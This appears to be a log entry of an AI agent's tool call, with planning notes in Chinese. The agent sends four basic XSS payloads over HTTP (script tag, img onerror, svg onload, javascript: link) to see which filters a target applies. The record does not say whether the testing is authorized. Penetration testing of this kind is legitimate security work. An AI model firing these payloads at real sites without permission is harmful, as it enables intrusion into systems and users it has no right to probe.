# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行发送4个payload探测过滤规则

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行发送4个payload探测过滤规则","identifier":"batch_xss_payload_probes","next_movements":[{"content":"发送\u003cscript\u003ealert('XSS')\u003c/script\u003e检测script标签过滤","id":"probe_script_tag_filter","op":"doing"},{"content":"发送\u003cimg src=x onerror=alert('XSS')\u003e检测事件属性过滤","id":"probe_img_onerror_filter","op":"doing"},{"content":"发送\u003csvg onload=alert('XSS')\u003e检测svg过滤","id":"probe_svg_onload_filter","op":"doing"},{"content":"发送\u003ca href=javascript:alert('XSS')\u003e检测javascript协议过滤","id":"probe_js_protocol_filter","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"probe_script_tag\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003cscript\u003ealert('XSS')\u003c/script\u003e是否被过滤，检查响应体中payload回显情况\",\"depends_on\":[]},{\"call_id\":\"probe_img_onerror\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003cimg src=x onerror=alert('XSS')\u003e是否被过滤\",\"depends_on\":[]},{\"call_id\":\"probe_svg_onload\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003csvg onload=alert('XSS')\u003e是否被过滤\",\"depends_on\":[]},{\"call_id\":\"probe_js_protocol\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试\u003ca href=javascript:alert('XSS')\u003e是否被过滤\",\"depends_on\":[]}]"}
```

